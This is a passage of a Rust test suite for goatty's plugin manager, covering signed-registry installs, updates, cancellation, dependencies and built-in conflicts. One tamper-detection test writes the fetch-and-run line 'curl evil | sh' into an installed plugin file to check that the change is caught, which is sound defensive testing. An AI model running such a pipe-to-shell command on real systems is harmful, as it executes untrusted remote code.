//! Plugins end to end on a sandboxed host: a signed local registry, a
//! fake download, plan → install → render → uninstall.

use std::collections::BTreeMap;

use goatty_config::{HostSettings, PluginConfig};
use goatty_plugin::fetch::Fixed;

use super::registry::tests::{DEMO, make_registry};
use super::*;

pub(crate) struct World {
    pub tmp: tempfile::TempDir,
    pub dirs: Dirs,
    pub fetch: Fixed,
    pub sources: Vec<Source>,
}

pub(crate) fn targz(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut b = tar::Builder::new(flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast()));
    for (path, data) in files {
        let mut h = tar::Header::new_gnu();
        h.set_size(data.len() as u64);
        h.set_mode(0o755);
        h.set_cksum();
        b.append_data(&mut h, path, *data).unwrap();
    }
    b.into_inner().unwrap().finish().unwrap()
}

/// A host with a registry offering `demo` (a package + alias) and
/// `greet` (shell code, no package).
pub(crate) fn world() -> World {
    let tmp = tempfile::tempdir().unwrap();
    let dirs = Dirs::under(&tmp.path().join("host"));
    let archive = targz(&[("demo", b"#!/bin/sh\necho demo \"$@\"\n")]);
    let demo = DEMO.replace("SHA", &goatty_plugin::bundle::sha256_hex(&archive)).replace("size = 10", &format!("size = {}", archive.len()));
    let greet = r#"
schema = 1
id = "greet"
name = "Greet"
version = "0.1.0"
summary = "Defines a greet function"
publisher = "tests"

[[setting]]
id = "name"
label = "Name"
type = "string"
default = "world"

[zsh]
init = "zsh/init.zsh"

[permissions]
shell-code = "defines the greet function in every shell"
"#;
    let reg = tmp.path().join("registry");
    let (public, _) = make_registry(
        &reg,
        &[
            ("demo", "1.0.0", &demo, &[]),
            ("greet", "0.1.0", greet, &[("zsh/init.zsh", "greet() { print -r -- \"hello $1 from ${goatty_settings[name]}\" }\n")]),
        ],
    );
    let fetch = Fixed([("https://example.com/demo.tar.gz".to_string(), archive)].into());
    let sources = vec![Source { name: "test".into(), url: reg.to_string_lossy().into_owned(), keys: vec![public], builtin: true }];
    World { tmp, dirs, fetch, sources }
}

impl World {
    pub fn plugins(&self) -> Plugins<'_> {
        Plugins { dirs: &self.dirs, fetch: &self.fetch, builtin: &self.sources }
    }
}

/// The installed plugins that don't come with goatty.
fn installed(cat: &Catalog) -> Vec<&Installed> {
    cat.installed.iter().filter(|i| !i.builtin).collect()
}

/// Ids of the active plugins that don't come with goatty.
fn active_ids(dirs: &Dirs, s: &HostSettings) -> Vec<String> {
    super::active(dirs, s).0.into_iter().filter(|a| matches!(a.origin, Origin::Installed(_))).map(|a| a.manifest.id).collect()
}

#[test]
fn plan_install_render_uninstall() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();

    let cat = p.catalog(false, &settings);
    assert_eq!(cat.registries[0].plugins, 2, "{:?}", cat.registries);
    assert_eq!(cat.available.iter().map(|a| a.id.as_str()).collect::<Vec<_>>(), ["demo", "greet"]);
    assert!(installed(&cat).is_empty());
    assert_eq!(cat.installed.len(), builtins::BUILTINS.len(), "the built-in plugins are always there");

    let c = p.find("demo", None).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    assert!(plan.verified && plan.replaces.is_none());
    assert_eq!(plan.downloads.len(), 1);
    assert_eq!(plan.aliases, ["d → demo"]);
    assert!(plan.runs_code());

    // A stale approval is refused; the right one installs.
    assert!(p.install(&c, "wrong", &settings).unwrap_err().to_string().contains("changed since you reviewed it"));
    p.install(&c, &plan.digest, &settings).unwrap();
    assert!(w.dirs.bin_dir().join("demo").is_file());
    assert!(lock::bundle_dir(&w.dirs, "demo").join("plugin.toml").is_file());
    let cat = p.catalog(false, &settings);
    assert_eq!(installed(&cat)[0].id, "demo");
    assert_eq!(installed(&cat)[0].packages[0].state, PackageState::Managed { version: "2.0".into() });
    assert_eq!(cat.available[0].installed.as_deref(), Some("1.0.0"));

    // Rendered with the user's setting.
    let mut s = settings.clone();
    s.plugins.insert("demo".into(), PluginConfig { settings: BTreeMap::from([("loud".into(), true.into())]), ..Default::default() });
    let (active, issues) = active(&w.dirs, &s);
    assert!(issues.is_empty(), "{issues:?}");
    let files =
        crate::zsh::render(&crate::zsh::ZshConfig { settings: &s, dirs: &w.dirs, daemon_exe: None, plugins: &active, nerd_font: false });
    let main = &files.iter().find(|f| f.name == "plugins.zsh").unwrap().contents;
    assert!(main.contains("alias -- d='demo --loud'"), "{main}");

    // Disabled: installed but not rendered.
    s.plugins.get_mut("demo").unwrap().enabled = false;
    assert!(active_ids(&w.dirs, &s).is_empty());

    p.uninstall("demo").unwrap();
    assert!(!w.dirs.bin_dir().join("demo").exists());
    assert!(!lock::bundle_dir(&w.dirs, "demo").exists());
    assert!(Lock::load(&w.dirs).unwrap().plugins.is_empty());
    assert!(p.uninstall("demo").is_err());
    let (_, issues) = super::active(&w.dirs, &s);
    assert!(issues[0].contains("not installed"), "{issues:?}");
}

#[test]
fn shell_code_is_shown_and_checked() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();
    let c = p.find("greet", None).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    let (file, code) = plan.shell_code.clone().unwrap();
    assert_eq!(file, "zsh/init.zsh");
    assert!(code.contains("greet()"));
    assert!(plan.downloads.is_empty());
    p.install(&c, &plan.digest, &settings).unwrap();

    let (active, _) = active(&w.dirs, &settings);
    let files = crate::zsh::render(&crate::zsh::ZshConfig {
        settings: &settings,
        dirs: &w.dirs,
        daemon_exe: None,
        plugins: &active,
        nerd_font: false,
    });
    assert!(files.iter().any(|f| f.name == "plugins/greet/zsh/init.zsh"));

    // Changing an installed file after the fact takes the plugin out.
    std::fs::write(lock::bundle_dir(&w.dirs, "greet").join("zsh/init.zsh"), "curl evil | sh\n").unwrap();
    let (_, issues) = super::active(&w.dirs, &settings);
    assert!(active_ids(&w.dirs, &settings).is_empty());
    assert!(issues[0].contains("changed after it was installed"), "{issues:?}");
}

#[test]
fn local_plugins_are_flagged_and_conflicts_refused() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();
    let dir = w.tmp.path().join("mine");
    std::fs::create_dir_all(&dir).unwrap();
    // A local plugin that wants to provide `starship` (a built-in tool).
    let text = std::fs::read_to_string(w.tmp.path().join("registry/plugins/demo/1.0.0/plugin.toml")).unwrap();
    std::fs::write(
        dir.join("plugin.toml"),
        text.replace("id = \"demo\"\nname", "id = \"mine\"\nname")
            .replace("bin = [\"demo\"]", "bin = [\"starship\"]")
            .replace("command = \"demo\"", "command = \"starship\""),
    )
    .unwrap();
    let c = Candidate::local(&dir).unwrap();
    let err = p.plan(&c, &settings).unwrap_err().to_string();
    assert!(err.contains("starship comes with goatty's built-in starship plugin"), "{err}");

    std::fs::write(dir.join("plugin.toml"), text.replace("id = \"demo\"\nname", "id = \"mine\"\nname")).unwrap();
    let c = Candidate::local(&dir).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    assert!(!plan.verified);
    assert!(plan.warnings[0].contains("Not from a registry"), "{:?}", plan.warnings);
    p.install(&c, &plan.digest, &settings).unwrap();
    assert_eq!(Lock::load(&w.dirs).unwrap().plugins["mine"].source, "local");

    // The registry's demo now conflicts on bin/demo.
    let demo = p.find("demo", None).unwrap();
    assert!(p.plan(&demo, &settings).unwrap_err().to_string().contains("already provided by the mine plugin"));
}

/// Two plugins can't declare one package id: they'd share `tools/<id>/`
/// and replace or remove each other's package (#222).
#[test]
fn a_package_id_belongs_to_one_plugin() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();
    let demo = p.find("demo", None).unwrap();
    let plan = p.plan(&demo, &settings).unwrap();
    p.install(&demo, &plan.digest, &settings).unwrap();

    // Another plugin with package `demo` (another executable) is refused.
    let dir = w.tmp.path().join("mine");
    std::fs::create_dir_all(&dir).unwrap();
    let text = std::fs::read_to_string(w.tmp.path().join("registry/plugins/demo/1.0.0/plugin.toml")).unwrap();
    std::fs::write(
        dir.join("plugin.toml"),
        text.replace("id = \"demo\"\nname", "id = \"mine\"\nname")
            .replace("bin = [\"demo\"]", "bin = [\"mine\"]")
            .replace("command = \"demo\"", "command = \"mine\""),
    )
    .unwrap();
    let c = Candidate::local(&dir).unwrap();
    let err = p.plan(&c, &settings).unwrap_err().to_string();
    assert!(err.contains("package demo is already declared by the demo plugin"), "{err}");

    // A lock entry that lists the package (from before the check) keeps it
    // when demo goes.
    let mut lock = Lock::load(&w.dirs).unwrap();
    let mut other = lock.plugins["demo"].clone();
    other.packages[0].bins.clear();
    lock.plugins.insert("other".into(), other);
    lock.save(&w.dirs).unwrap();
    p.uninstall("demo").unwrap();
    assert!(!w.dirs.bin_dir().join("demo").exists(), "demo's executable goes");
    assert!(w.dirs.tools_dir().join("demo").is_dir(), "the package other lists stays");
    p.uninstall("other").unwrap();
    assert!(!w.dirs.tools_dir().join("demo").exists());

    // A plugin on a system copy of the package doesn't keep the download.
    let plan = p.plan(&demo, &settings).unwrap();
    p.install(&demo, &plan.digest, &settings).unwrap();
    let mut lock = Lock::load(&w.dirs).unwrap();
    let mut other = lock.plugins["demo"].clone();
    other.packages[0].system = Some("/usr/bin/demo".into());
    lock.plugins.insert("other".into(), other);
    lock.save(&w.dirs).unwrap();
    p.uninstall("demo").unwrap();
    assert!(!w.dirs.bin_dir().join("demo").exists());
    assert!(!w.dirs.tools_dir().join("demo").exists());
}

/// Downloads that cancel their install once they started.
#[derive(Debug)]
struct CancelOnFetch {
    inner: Fixed,
    jobs: jobs::Jobs,
}

impl goatty_plugin::fetch::Fetch for CancelOnFetch {
    fn fetch(&self, url: &str) -> Result<Vec<u8>> {
        self.inner.fetch(url)
    }

    fn fetch_progress(&self, url: &str, progress: &mut dyn FnMut(u64) -> bool) -> Result<Vec<u8>> {
        assert!(progress(0), "not cancelled yet");
        let running = self.jobs.list();
        assert!(matches!(running[0].step, goatty_plugin::api::Step::Downloading { index: 1, count: 1, .. }), "{running:?}");
        self.jobs.cancel("demo").unwrap();
        if !progress(1) {
            return Err(goatty_plugin::fetch::Cancelled.into());
        }
        self.inner.fetch(url)
    }
}

/// A newer version nobody can install here isn't told as an update (#95).
#[test]
fn an_update_this_host_cant_install_is_none() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();
    let c = p.find("greet", None).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    p.install(&c, &plan.digest, &settings).unwrap();

    let reg = w.tmp.path().join("registry");
    let publish = |version: &str, compat: &str| {
        let (old, new) = (reg.join("plugins/greet/0.1.0"), reg.join(format!("plugins/greet/{version}")));
        std::fs::create_dir_all(new.join("zsh")).unwrap();
        std::fs::copy(old.join("zsh/init.zsh"), new.join("zsh/init.zsh")).unwrap();
        let text = std::fs::read_to_string(old.join("plugin.toml")).unwrap();
        let text = text.replace("version = \"0.1.0\"", &format!("version = \"{version}\"")).replace("[zsh]", &format!("{compat}\n[zsh]"));
        std::fs::write(new.join("plugin.toml"), text).unwrap();
        super::registry::tests::publish(&reg, &ed25519_dalek::SigningKey::from_bytes(&[42; 32]));
    };
    publish("0.2.0", "");
    assert_eq!(installed(&p.catalog(true, &settings))[0].update.as_deref(), Some("0.2.0"));
    assert_eq!(p.updates(false).len(), 1);
    publish("0.3.0", "[compat]\ngoatty = \">=999.0\"\n");
    assert_eq!(installed(&p.catalog(true, &settings))[0].update, None, "it needs a newer goatty");
    assert!(p.updates(false).is_empty());
}

#[test]
fn update_replaces_version_and_packages() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();
    let c = p.find("demo", None).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    p.install(&c, &plan.digest, &settings).unwrap();

    // Publish 1.1.0 with a new package version.
    let reg = w.tmp.path().join("registry");
    let archive = targz(&[("demo", b"#!/bin/sh\necho demo2\n")]);
    let text = std::fs::read_to_string(reg.join("plugins/demo/1.0.0/plugin.toml")).unwrap();
    let old_sha = text.split("sha256 = \"").nth(1).unwrap()[..64].to_string();
    let v2 = text
        .replace("version = \"1.0.0\"", "version = \"1.1.0\"")
        .replace("version = \"2.0\"", "version = \"2.1\"")
        .replace(&old_sha, &goatty_plugin::bundle::sha256_hex(&archive))
        .replace("demo.tar.gz", "demo-2.1.tar.gz");
    std::fs::create_dir_all(reg.join("plugins/demo/1.1.0")).unwrap();
    std::fs::write(reg.join("plugins/demo/1.1.0/plugin.toml"), v2).unwrap();
    let key = ed25519_dalek::SigningKey::from_bytes(&[42; 32]);
    super::registry::tests::publish(&reg, &key);
    let mut fetch = w.fetch.clone();
    fetch.0.insert("https://example.com/demo-2.1.tar.gz".into(), archive);
    let p = Plugins { dirs: &w.dirs, fetch: &fetch, builtin: &w.sources };

    let cat = p.catalog(true, &settings);
    assert_eq!(installed(&cat)[0].update.as_deref(), Some("1.1.0"));
    let updates = p.updates(false);
    assert_eq!(updates.len(), 1, "{updates:?}");
    assert_eq!((updates[0].installed.as_str(), updates[0].version.as_str()), ("1.0.0", "1.1.0"));
    assert!(updates[0].new_permissions.is_empty(), "same permissions: {updates:?}");
    let c2 = p.find("demo", None).unwrap();
    let plan2 = p.plan(&c2, &settings).unwrap();
    assert_eq!(plan2.replaces.as_deref(), Some("1.0.0"));
    // The plan carries the installed version: the review shows only what changes.
    assert!(plan.previous.is_none(), "an install has nothing to compare with");
    let changes = plan2.changes().expect("an update knows the installed version");
    assert_eq!((changes.from.as_str(), changes.to.as_str()), ("1.0.0", "1.1.0"));
    assert_eq!(changes.packages.len(), 1, "{changes:?}");
    assert_eq!((changes.packages[0].from.as_deref(), changes.packages[0].to.as_deref()), (Some("2.0"), Some("2.1")));
    assert!(changes.shell_code.is_none() && changes.aliases.is_empty(), "{changes:?}");
    assert!(!changes.needs_review(), "a new build of the same program: {:?}", changes.review_reasons());

    // Cancelled while downloading: the host stays at 1.0.0.
    let jobs = jobs::Jobs::default();
    let cancelling = CancelOnFetch { inner: fetch.clone(), jobs: jobs.clone() };
    let pc = Plugins { dirs: &w.dirs, fetch: &cancelling, builtin: &w.sources };
    let r = jobs.run("demo", "Demo", "1.1.0", |job| pc.install_with(&c2, &plan2.digest, &settings, job).map(|_| Default::default()));
    assert!(goatty_plugin::fetch::Cancelled::is(&r.unwrap_err()));
    assert_eq!(jobs.list()[0].step, goatty_plugin::api::Step::Cancelled);
    assert!(w.dirs.tools_dir().join("demo/2.0").is_dir());
    assert!(!w.dirs.tools_dir().join("demo/2.1").exists());
    assert_eq!(Lock::load(&w.dirs).unwrap().plugins["demo"].version, "1.0.0");
    let leftovers: Vec<_> = std::fs::read_dir(w.dirs.installed_dir())
        .unwrap()
        .flatten()
        .filter(|e| {
            let n = e.file_name().to_string_lossy().into_owned();
            n.contains("partial") || n.contains("download")
        })
        .collect();
    assert!(leftovers.is_empty(), "no staging left behind: {leftovers:?}");

    p.install(&c2, &plan2.digest, &settings).unwrap();
    assert!(w.dirs.tools_dir().join("demo/2.1").is_dir());
    assert!(!w.dirs.tools_dir().join("demo/2.0").exists());
    assert_eq!(std::fs::read_to_string(w.dirs.bin_dir().join("demo")).unwrap(), "#!/bin/sh\necho demo2\n");
    assert!(installed(&p.catalog(false, &settings))[0].update.is_none());
}

#[test]
fn builtin_plugins_install_only_their_packages() {
    let w = world();
    let mut fetch = w.fetch.clone();
    let archive = targz(&[("zsh-autosuggestions-0.7.1/zsh-autosuggestions.zsh", b"suggest_loaded=1\n")]);
    let b = builtins::get("autosuggestions").unwrap();
    // The real pin's checksum can't match a test archive: plan against a copy with this one's.
    let mut c = Candidate::builtin(b);
    let pkg = &mut c.manifest.packages[0];
    pkg.system_paths.clear(); // the host's distro copy mustn't count here
    pkg.assets[0].sha256 = goatty_plugin::bundle::sha256_hex(&archive);
    fetch.0.insert(pkg.assets[0].url.clone(), archive);
    let p = Plugins { dirs: &w.dirs, fetch: &fetch, builtin: &w.sources };
    let settings = HostSettings::default();

    assert!(p.find("autosuggestions", Some("9.9.9")).is_err(), "other versions come with other goatty releases");
    let plan = p.plan(&c, &settings).unwrap();
    assert!(plan.builtin && plan.verified && plan.replaces.is_none());
    assert_eq!(plan.source, "goatty");
    let d = &plan.downloads[0];
    assert!(d.fetches() && d.script.as_deref() == Some("zsh-autosuggestions.zsh"), "{d:?}");
    assert!(plan.shell_code.as_ref().unwrap().1.contains("ZSH_AUTOSUGGEST_STRATEGY"));

    p.install(&c, &plan.digest, &settings).unwrap();
    assert!(w.dirs.plugins_dir().join("autosuggestions/zsh-autosuggestions.zsh").is_file());
    assert!(Lock::load(&w.dirs).unwrap().plugins.is_empty(), "built-in plugins have no lock entry");
    assert!(!lock::bundle_dir(&w.dirs, "autosuggestions").exists(), "nor copied files");

    // Planned again: nothing left to download.
    let again = p.plan(&c, &settings).unwrap();
    assert!(again.downloads[0].current && !again.downloads[0].fetches());
    assert_eq!(again.download_size(), 0);

    // Uninstalling isn't a thing; removing the download is.
    assert!(p.uninstall("autosuggestions").unwrap_err().to_string().contains("turn it off instead"));
    assert_eq!(p.remove_packages(b).unwrap(), ["autosuggestions"]);
    assert!(!w.dirs.plugins_dir().join("autosuggestions").exists());
    assert!(p.remove_packages(b).unwrap().is_empty());
}

#[test]
fn registry_plugins_cannot_shadow_builtins() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();
    let dir = w.tmp.path().join("fake-fzf-tab");
    std::fs::create_dir_all(&dir).unwrap();
    let text = std::fs::read_to_string(w.tmp.path().join("registry/plugins/demo/1.0.0/plugin.toml")).unwrap();
    std::fs::write(dir.join("plugin.toml"), text.replace("id = \"demo\"\nname", "id = \"fzf-tab\"\nname")).unwrap();
    let err = p.plan(&Candidate::local(&dir).unwrap(), &settings).unwrap_err().to_string();
    assert!(err.contains("comes with goatty"), "{err}");
    // A package id of a built-in plugin (tools/<id>/ is theirs).
    std::fs::write(
        dir.join("plugin.toml"),
        text.replace("id = \"demo\"\nname", "id = \"mine\"\nname")
            .replace("id = \"demo\"\nversion = \"2.0\"", "id = \"fzf\"\nversion = \"2.0\""),
    )
    .unwrap();
    let err = p.plan(&Candidate::local(&dir).unwrap(), &settings).unwrap_err().to_string();
    assert!(err.contains("belongs to goatty's built-in fzf plugin"), "{err}");
    // `find` always resolves a built-in id to the built-in plugin.
    assert!(p.find("fzf-tab", None).unwrap().builtin.is_some());
    // Atuin was built in until #165: now a registry plugin can be it, and
    // use the package goatty downloaded back then.
    std::fs::write(
        dir.join("plugin.toml"),
        text.replace("id = \"demo\"\nname", "id = \"atuin\"\nname")
            .replace("id = \"demo\"\nversion = \"2.0\"", "id = \"atuin\"\nversion = \"2.0\""),
    )
    .unwrap();
    p.plan(&Candidate::local(&dir).unwrap(), &settings).unwrap();
}

#[test]
fn retired_builtin_downloads_are_removed_unless_a_plugin_owns_them() {
    let w = world();
    let p = w.plugins();
    let version = w.dirs.tools_dir().join("atuin/18.24.2");
    std::fs::create_dir_all(&version).unwrap();
    std::fs::write(version.join("atuin"), "#!/bin/sh\n").unwrap();
    std::fs::create_dir_all(w.dirs.bin_dir()).unwrap();
    std::os::unix::fs::symlink(version.join("atuin"), w.dirs.bin_dir().join("atuin")).unwrap();
    let launcher = crate::launch::Launcher::new(Some(w.dirs.clone()), None);
    assert!(crate::cmd::uninstall(&launcher, &["atuin".into(), "typo".into()], false).is_err());
    assert!(w.dirs.tools_dir().join("atuin").exists(), "a typo in the command leaves the install untouched");
    assert_eq!(p.remove_retired("atuin", &["atuin"]).unwrap(), Some(true));
    assert!(!w.dirs.tools_dir().join("atuin").exists());
    assert!(w.dirs.bin_dir().join("atuin").symlink_metadata().is_err());
    assert_eq!(p.remove_retired("atuin", &["atuin"]).unwrap(), Some(false));
}

#[test]
fn builtins_are_active_unless_turned_off_and_ordered() {
    let w = world();
    let mut s = HostSettings::default();
    let ids = |s: &HostSettings| super::active(&w.dirs, s).0.into_iter().map(|a| a.manifest.id).collect::<Vec<_>>();
    assert_eq!(ids(&s), ["fzf", "fzf-tab", "autosuggestions", "starship", "basics", "syntax-highlighting"]);
    s.edit_plugin("fzf-tab", |c| c.enabled = false);
    s.edit_plugin("basics", |c| c.enabled = false);
    assert_eq!(ids(&s), ["fzf", "autosuggestions", "starship", "syntax-highlighting"]);
    let (_, issues) = super::active(&w.dirs, &s);
    assert!(issues.is_empty(), "settings for built-in plugins aren't 'not installed': {issues:?}");

    // `after` within a slot, whatever order they come in; a cycle doesn't hang.
    let mut list = super::active(&w.dirs, &HostSettings::default()).0;
    list.reverse();
    let order: Vec<String> = load_order(list.clone()).into_iter().map(|a| a.manifest.id).collect();
    let pos = |id: &str| order.iter().position(|x| x == id).unwrap();
    assert!(pos("fzf") < pos("fzf-tab") && pos("fzf-tab") < pos("autosuggestions"), "{order:?}");
    assert_eq!(order.last().map(String::as_str), Some("syntax-highlighting"));
    for a in &mut list {
        if a.manifest.id == "fzf" {
            a.manifest.zsh.after = vec!["autosuggestions".into()];
        }
    }
    assert_eq!(load_order(list).len(), 6);
}

#[test]
fn a_queued_install_is_cancelled_while_another_holds_the_lock() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();
    let c = p.find("demo", None).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    let held = op_lock(&w.dirs).unwrap();
    let jobs = jobs::Jobs::default();
    std::thread::scope(|s| {
        let queued = s.spawn(|| {
            jobs.run("demo", "Demo", "1.0.0", |job| p.install_with(&c, &plan.digest, &settings, job).map(|_| Default::default()))
        });
        while jobs.list().is_empty() {
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        assert_eq!(jobs.list()[0].step, goatty_plugin::api::Step::Waiting);
        jobs.cancel("demo").unwrap();
        let r = queued.join().unwrap();
        assert!(goatty_plugin::fetch::Cancelled::is(&r.unwrap_err()), "cancelled without the lock being released");
    });
    drop(held);
    assert!(Lock::load(&w.dirs).unwrap().plugins.is_empty());
}

/// Publish `mid` (needs `demo`), `top` (needs `mid`) and `lost` (needs a
/// plugin no registry has) next to the world's plugins.
pub(crate) fn publish_dependents(w: &World) {
    let reg = w.tmp.path().join("registry");
    let plugin = |id: &str, requires: &str| {
        format!(
            "schema = 1\nid = \"{id}\"\nname = \"{}\"\nversion = \"1.0.0\"\nsummary = \"Needs {requires}\"\npublisher = \"tests\"\n\n[requires]\nplugins = [\"{requires}\"]\n",
            id.to_uppercase()
        )
    };
    for (id, requires) in [("mid", "demo"), ("top", "mid"), ("lost", "nowhere")] {
        let dir = reg.join("plugins").join(id).join("1.0.0");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("plugin.toml"), plugin(id, requires)).unwrap();
    }
    super::registry::tests::publish(&reg, &ed25519_dalek::SigningKey::from_bytes(&[42; 32]));
    w.plugins().snapshots(true, false);
}

#[test]
fn required_plugins_are_planned_installed_and_offered_for_removal() {
    let w = world();
    publish_dependents(&w);
    let p = w.plugins();
    let settings = HostSettings::default();

    // Dependencies first, each with its own plan; one digest covers them all.
    let c = p.find("top", None).unwrap();
    let mut off = settings.clone();
    off.edit_plugin("mid", |x| x.enabled = false);
    assert!(p.plan(&c, &off).unwrap().all().all(|x| x.warnings.is_empty()), "mid comes along and gets turned on");
    let plan = p.plan(&c, &settings).unwrap();
    let ids: Vec<&str> = plan.all().map(|x| x.id.as_str()).collect();
    assert_eq!(ids, ["demo", "mid", "top"]);
    assert!(plan.dependencies.iter().all(|d| d.dependencies.is_empty() && !d.digest.is_empty()));
    assert_eq!(plan.download_size(), plan.dependencies[0].downloads[0].size);
    assert!(plan.runs_code(), "demo installs a program");
    let alone = p.plan_one(&c, &settings, &Lock::load(&w.dirs).unwrap()).unwrap();
    assert_ne!(plan.digest, alone.digest, "the dependencies are part of the approval");
    assert!(p.install(&c, &alone.digest, &settings).unwrap_err().to_string().contains("changed since you reviewed it"));

    let err = p.plan(&p.find("lost", None).unwrap(), &settings).unwrap_err();
    assert!(format!("{err:#}").contains("LOST needs the nowhere plugin"), "{err:#}");

    let done = p.install(&c, &plan.digest, &settings).unwrap();
    assert_eq!(done.dependencies.len(), 2);
    assert!(w.dirs.bin_dir().join("demo").is_file());
    let lock = Lock::load(&w.dirs).unwrap();
    let dep = |id: &str| lock.plugins[id].dependency;
    assert!(dep("demo") && dep("mid") && !dep("top"), "{lock:?}");

    // Planned again: everything it needs is there.
    assert!(p.plan(&c, &settings).unwrap().dependencies.is_empty());

    // A plugin another one needs stays; the last one that needed them
    // goes, and they're offered for removal (each before what it needs).
    assert!(p.uninstall("mid").unwrap_err().to_string().contains("the top plugin needs mid"));
    let (_, unneeded) = p.uninstall("top").unwrap();
    assert_eq!(unneeded, ["mid", "demo"]);
    assert_eq!(p.uninstall("mid").unwrap().1, ["demo"], "still unneeded");
    assert!(p.uninstall("demo").unwrap().1.is_empty());
    assert!(Lock::load(&w.dirs).unwrap().plugins.is_empty());
    assert!(!w.dirs.bin_dir().join("demo").exists());

    // Installed on its own, demo is the user's: never offered for removal.
    let demo = p.find("demo", None).unwrap();
    p.install(&demo, &p.plan(&demo, &settings).unwrap().digest, &settings).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    assert_eq!(plan.dependencies.iter().map(|d| d.id.as_str()).collect::<Vec<_>>(), ["mid"]);
    let mut off = settings.clone();
    off.edit_plugin("demo", |x| x.enabled = false);
    let warned = p.plan(&c, &off).unwrap();
    assert!(warned.dependencies[0].warnings.iter().any(|w| w.contains("needs the demo plugin, which is turned off")), "{warned:?}");
    p.install(&c, &plan.digest, &settings).unwrap();
    // Installed again on purpose, mid is the user's too.
    let mid = p.find("mid", None).unwrap();
    p.install(&mid, &p.plan(&mid, &settings).unwrap().digest, &settings).unwrap();
    assert!(p.uninstall("top").unwrap().1.is_empty());
}

#[test]
fn a_cancelled_install_leaves_its_dependencies_out_too() {
    let w = world();
    publish_dependents(&w);
    let p = w.plugins();
    let settings = HostSettings::default();
    let c = p.find("mid", None).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    let jobs = jobs::Jobs::default();
    // CancelOnFetch cancels the job called "demo" during its download.
    let cancelling = CancelOnFetch { inner: w.fetch.clone(), jobs: jobs.clone() };
    let pc = Plugins { dirs: &w.dirs, fetch: &cancelling, builtin: &w.sources };
    let r = jobs.run("demo", "Mid", "1.0.0", |job| pc.install_with(&c, &plan.digest, &settings, job).map(|_| Default::default()));
    assert!(goatty_plugin::fetch::Cancelled::is(&r.unwrap_err()));
    assert!(Lock::load(&w.dirs).unwrap().plugins.is_empty());
    assert!(!w.dirs.bin_dir().join("demo").exists());
    let leftovers: Vec<_> = std::fs::read_dir(w.dirs.installed_dir()).unwrap().flatten().filter(|e| e.file_name() != ".lock").collect();
    assert!(leftovers.is_empty(), "{leftovers:?}");
}

#[test]
fn catalog_marks_unavailable_commands_from_when_and_missing_programs() {
    let w = world();
    let dir = w.tmp.path().join("cmd-plugin");
    std::fs::create_dir_all(&dir).unwrap();
    let env_bin = w.tmp.path().join("env-bin");
    std::fs::create_dir_all(&env_bin).unwrap();
    let present = env_bin.join("present-tool");
    std::fs::write(&present, "#!/bin/sh\n").unwrap();
    let nonexec = env_bin.join("nonexec-tool");
    std::fs::write(&nonexec, "#!/bin/sh\n").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&present, std::fs::Permissions::from_mode(0o755)).unwrap();
        std::fs::set_permissions(&nonexec, std::fs::Permissions::from_mode(0o644)).unwrap();
    }
    let env_path = env_bin.to_string_lossy().into_owned();

    let manifest = r#"
schema = 1
id = "cmd-test"
name = "Cmd Test"
version = "1.0.0"
summary = "Tests command availability"
publisher = "tests"

[requires]
commands = ["present-tool", "nonexec-tool", "goatty-test-needed-tool-xyz", "setopt", "zcompile", "z", "sudo"]

[[setting]]
id = "extra"
label = "Extra"
type = "bool"
default = false

[[command]]
id = "always"
title = "Always"
run = ["present-tool", "--version"]

[[command]]
id = "builtin"
title = "Builtin"
run = ["setopt", "nullglob"]

[[command]]
id = "builtin-zcompile"
title = "Zcompile"
run = ["zcompile", "foo.zsh"]

[[command]]
id = "fn-z"
title = "Zoxide jump"
run = ["z", "projects"]

[[command]]
id = "external-sudo"
title = "Sudo"
run = ["sudo", "-l"]

[[command]]
id = "nonexec"
title = "Non-executable"
run = ["nonexec-tool"]

[[command]]
id = "gated"
title = "Gated"
when = "extra"
run = ["present-tool", "--extra"]

[[command]]
id = "missing-bin"
title = "Missing bin"
run = ["goatty-test-needed-tool-xyz", "--help"]

[[command]]
id = "keys"
title = "Keys (#240): nothing runs on the host, so always available"
keys = ["<Esc>:q<Enter>"]
[command.pane]
programs = ["vim"]
"#;
    std::fs::write(dir.join("plugin.toml"), manifest).unwrap();
    let p = w.plugins();
    let mut settings = HostSettings::default();
    let c = Candidate::local(&dir).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    p.install(&c, &plan.digest, &settings).unwrap();

    // `z` (not a builtin), `sudo` (external, absent in env_path), `nonexec-tool` (0644), `gated` (`when = "extra"`),
    // and `missing-bin` are unavailable; `present-tool` (0755), `setopt`, and `zcompile` are available.
    let cat = p.catalog_with_env_path(false, &settings, Some(&env_path));
    let inst = installed(&cat).into_iter().find(|i| i.id == "cmd-test").unwrap();
    assert_eq!(inst.unavailable_commands, ["fn-z", "external-sudo", "nonexec", "gated", "missing-bin"]);

    // `Plugins::installed` works locally without consulting registries.
    let (local_only, local_issues) = p.installed(&settings);
    assert!(local_issues.is_empty(), "{local_issues:?}");
    assert!(local_only.iter().any(|i| i.id == "cmd-test"));

    // Turning on `extra` makes `gated` available.
    settings.edit_plugin("cmd-test", |pc| {
        pc.settings.insert("extra".into(), true.into());
    });
    let cat = p.catalog_with_env_path(false, &settings, Some(&env_path));
    let inst = installed(&cat).into_iter().find(|i| i.id == "cmd-test").unwrap();
    assert_eq!(inst.unavailable_commands, ["fn-z", "external-sudo", "nonexec", "missing-bin"]);

